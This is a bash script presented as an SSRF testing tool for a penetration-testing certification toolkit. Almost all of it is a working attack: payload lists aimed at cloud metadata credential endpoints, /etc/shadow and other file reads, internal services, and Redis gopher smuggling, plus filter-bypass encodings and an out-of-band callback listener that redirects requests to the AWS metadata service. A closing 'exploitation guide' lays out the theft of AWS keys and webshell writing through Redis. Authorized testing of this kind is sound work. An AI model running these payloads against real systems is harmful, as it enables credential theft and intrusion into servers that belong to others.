#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - SSRF Tester
#
# Usage:
#   ./ssrf_tester.sh <URL_WITH_PARAM> [CALLBACK_HOST] [OUTPUT_DIR]
#
# Examples:
#   ./ssrf_tester.sh "http://10.10.10.10/fetch?url=SSRF" 192.168.45.178
#   ./ssrf_tester.sh "http://10.10.10.10/api/load" 192.168.45.178
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
# A fixed field index ($7) breaks on a VPN/tunnel default route with no
# gateway hop - e.g. HTB's OpenVPN tun0 - where `ip route get 1` omits
# the "via <gw> dev eth0" segment and shifts fields, silently grabbing
# the trailing uid value instead of the real IP. Search for the field
# after the literal "src" token instead, which works either way.
CALLBACK="${2:-$(ip route get 1 2>/dev/null | awk '{for(i=1;i<=NF;i++) if ($i=="src") {print $(i+1); exit}}')}"
[[ -z "$CALLBACK" ]] && CALLBACK="KALI_IP"
OUT="${3:-/tmp/ssrf_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 'http://TARGET/page?url=SSRF' [CALLBACK_IP] [OUTPUT_DIR]"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║              SSRF INJECTION TESTER                      ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target   : $TARGET_URL"
echo "Callback : $CALLBACK"
echo "Output   : $OUT"
echo

# ─────────────────────────────────────────────
# SSRF Payload Categories
# ─────────────────────────────────────────────

declare -A SSRF_PAYLOADS

# Cloud metadata services
SSRF_PAYLOADS["AWS_metadata"]="http://169.254.169.254/latest/meta-data/"
SSRF_PAYLOADS["AWS_userdata"]="http://169.254.169.254/latest/user-data"
SSRF_PAYLOADS["AWS_creds"]="http://169.254.169.254/latest/meta-data/iam/security-credentials/"
SSRF_PAYLOADS["AWS_IMDSv2"]="http://169.254.169.254/latest/api/token"
SSRF_PAYLOADS["GCP_metadata"]="http://metadata.google.internal/computeMetadata/v1/instance/"
SSRF_PAYLOADS["Azure_metadata"]="http://169.254.169.254/metadata/instance?api-version=2021-02-01"
SSRF_PAYLOADS["DigitalOcean"]="http://169.254.169.254/metadata/v1.json"

# Localhost internal services
SSRF_PAYLOADS["localhost_80"]="http://localhost/"
SSRF_PAYLOADS["localhost_admin"]="http://localhost/admin"
SSRF_PAYLOADS["localhost_8080"]="http://localhost:8080/"
SSRF_PAYLOADS["localhost_8443"]="https://localhost:8443/"
SSRF_PAYLOADS["internal_jenkins"]="http://localhost:8080/script"
SSRF_PAYLOADS["internal_redis"]="http://localhost:6379/"
SSRF_PAYLOADS["internal_elastic"]="http://localhost:9200/"
SSRF_PAYLOADS["internal_mongo"]="http://localhost:27017/"
SSRF_PAYLOADS["internal_k8s"]="https://localhost:10250/pods"
SSRF_PAYLOADS["internal_consul"]="http://localhost:8500/v1/catalog/services"
SSRF_PAYLOADS["internal_vault"]="http://localhost:8200/v1/sys/mounts"

# Protocol smuggling
SSRF_PAYLOADS["file_passwd"]="file:///etc/passwd"
SSRF_PAYLOADS["file_shadow"]="file:///etc/shadow"
SSRF_PAYLOADS["file_hosts"]="file:///etc/hosts"
SSRF_PAYLOADS["file_win_hosts"]="file:///C:/Windows/System32/drivers/etc/hosts"
SSRF_PAYLOADS["dict_redis"]="dict://localhost:6379/INFO"
SSRF_PAYLOADS["gopher_redis"]="gopher://localhost:6379/_INFO%0D%0A"
SSRF_PAYLOADS["ftp_ssrf"]="ftp://localhost:21/"

# Bypass techniques
SSRF_PAYLOADS["bypass_decimal"]="http://2130706433/"           # 127.0.0.1 decimal
SSRF_PAYLOADS["bypass_hex"]="http://0x7f000001/"               # 127.0.0.1 hex
SSRF_PAYLOADS["bypass_octal"]="http://0177.0.0.1/"            # 127.0.0.1 octal
SSRF_PAYLOADS["bypass_short"]="http://127.1/"                  # short form
SSRF_PAYLOADS["bypass_ipv6"]="http://[::1]/"                   # IPv6 localhost
SSRF_PAYLOADS["bypass_redirect"]="http://$CALLBACK:8080/redirect?to=http://169.254.169.254/"
SSRF_PAYLOADS["bypass_xip"]="http://127.0.0.1.xip.io/"        # DNS rebinding
SSRF_PAYLOADS["bypass_crlf"]="http://localhost/%0D%0AHOST:localhost"

# OOB callback (blind SSRF detection)
SSRF_PAYLOADS["oob_http"]="http://${CALLBACK}:8080/ssrf_probe"
SSRF_PAYLOADS["oob_dns"]="http://ssrf.${CALLBACK}.nip.io/"

# ─────────────────────────────────────────────
# Test function
# ─────────────────────────────────────────────
HITS=0
TESTED=0

test_ssrf() {
    local name="$1" payload="$2"
    TESTED=$((TESTED + 1))

    # Replace SSRF marker in URL
    local TEST_URL="${TARGET_URL//SSRF/$payload}"

    RESPONSE=$(curl -sk \
        --max-time 8 \
        -w "\n###STATUS###%{http_code}###SIZE###%{size_download}" \
        "$TEST_URL" 2>/dev/null)

    HTTP_CODE=$(echo "$RESPONSE" | grep "###STATUS###" | grep -oP '###STATUS###\K[0-9]+')
    BODY=$(echo "$RESPONSE" | grep -v "###STATUS###")
    SIZE=$(echo "$RESPONSE" | grep -oP '###SIZE###\K[0-9]+')

    # Detect hits
    HIT=false
    if echo "$BODY" | grep -qiE 'ami-id|instance-id|iam|security-credentials|computeMetadata'; then
        hit "AWS/GCP METADATA: $name"
        HIT=true
    elif echo "$BODY" | grep -qiE 'root:x:|root::|daemon:|nobody:'; then
        hit "FILE READ (/etc/passwd): $name"
        HIT=true
    elif echo "$BODY" | grep -qiE '\[boot loader\]|for 16-bit|win.ini'; then
        hit "WINDOWS FILE READ: $name"
        HIT=true
    elif echo "$BODY" | grep -qiE 'redis_version|Server: redis|FULLRESYNC'; then
        hit "INTERNAL REDIS: $name"
        HIT=true
    elif echo "$BODY" | grep -qiE '"tagline".*"You Know"|\{.*"cluster_name"'; then
        hit "INTERNAL ELASTICSEARCH: $name"
        HIT=true
    elif [[ "$HTTP_CODE" == "200" && "$SIZE" -gt 100 && "$SIZE" != "" ]]; then
        warn "Possible hit (HTTP $HTTP_CODE, ${SIZE}B): $name → $payload"
        HIT=true
    fi

    if [[ "$HIT" == true ]]; then
        HITS=$((HITS + 1))
        {
            echo "=== HIT: $name ==="
            echo "URL: $TEST_URL"
            echo "HTTP: $HTTP_CODE | Size: $SIZE"
            echo "$BODY" | head -n 30
            echo
        } >> "$OUT/ssrf_hits.txt"
        echo "$BODY" | head -n 20
    fi

    printf "\r[*] Tested: %d | Hits: %d | Current: %-35s" "$TESTED" "$HITS" "$name"
}

# ─────────────────────────────────────────────
# Start Listener for OOB Detection
# ─────────────────────────────────────────────
info "Starting OOB listener on port 8080..."
echo "  (HTTP requests hitting $CALLBACK:8080 = blind SSRF confirmed)"
python3 -c "
import http.server, threading, urllib.parse
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print(f'\n\033[91m[!!!] BLIND SSRF HIT: {self.path} from {self.client_address[0]}\033[0m')
        self.send_response(302)
        self.send_header('Location','http://169.254.169.254/latest/meta-data/')
        self.end_headers()
    def log_message(self, *a): pass
s=http.server.HTTPServer(('0.0.0.0', 8080), H)
t=threading.Thread(target=s.handle_request)
t.start()
" 2>/dev/null &
LISTENER_PID=$!
sleep 1

# ─────────────────────────────────────────────
# Run Tests
# ─────────────────────────────────────────────
info "Testing ${#SSRF_PAYLOADS[@]} SSRF payloads..."
echo

for name in "${!SSRF_PAYLOADS[@]}"; do
    test_ssrf "$name" "${SSRF_PAYLOADS[$name]}"
done

kill $LISTENER_PID 2>/dev/null || true
echo
echo

# ─────────────────────────────────────────────
# Manual Reference
# ─────────────────────────────────────────────
echo -e "${CYAN}"
echo "============================================================"
echo "          SSRF MANUAL EXPLOITATION GUIDE"
echo "============================================================"
echo -e "${NC}"

echo -e "${GREEN}[AWS Metadata Exfil Chain]:${NC}"
echo "  # Step 1: Get role name:"
echo "  curl 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'"
echo "  # Step 2: Get temp creds:"
echo "  curl 'http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>'"
echo "  # Extracts: AccessKeyId, SecretAccessKey, Token"
echo
echo -e "${GREEN}[Gopher SSRF → Redis RCE]:${NC}"
echo "  # Write webshell via Redis SSRF:"
echo '  gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A...'
echo "  # Use: https://github.com/tarunkant/Gopherus"
echo "  gopherus --exploit redis"
echo
echo -e "${GREEN}[SSRF → Internal Admin Panels]:${NC}"
echo "  http://localhost/manager/html          # Tomcat Manager"
echo "  http://localhost:4848/                 # GlassFish admin"
echo "  http://localhost:9000/                 # SonarQube"
echo "  http://localhost:8161/admin/           # ActiveMQ"
echo "  http://localhost:5601/                 # Kibana"
echo
echo -e "${GREEN}[DNS Rebinding Bypass]:${NC}"
echo "  # Register: ssrf.<YOUR_IP>.nip.io → resolves to <YOUR_IP>"
echo "  # After TTL expires, rebind to 127.0.0.1 to bypass checks"
echo "  # Tools: singularity.nip.io, rebinder"
echo

echo
ok "SSRF tests complete → $OUT"
[[ -f "$OUT/ssrf_hits.txt" ]] && hit "Hits found! See: $OUT/ssrf_hits.txt" || warn "No clear hits. Try blind SSRF with Burp Collaborator."
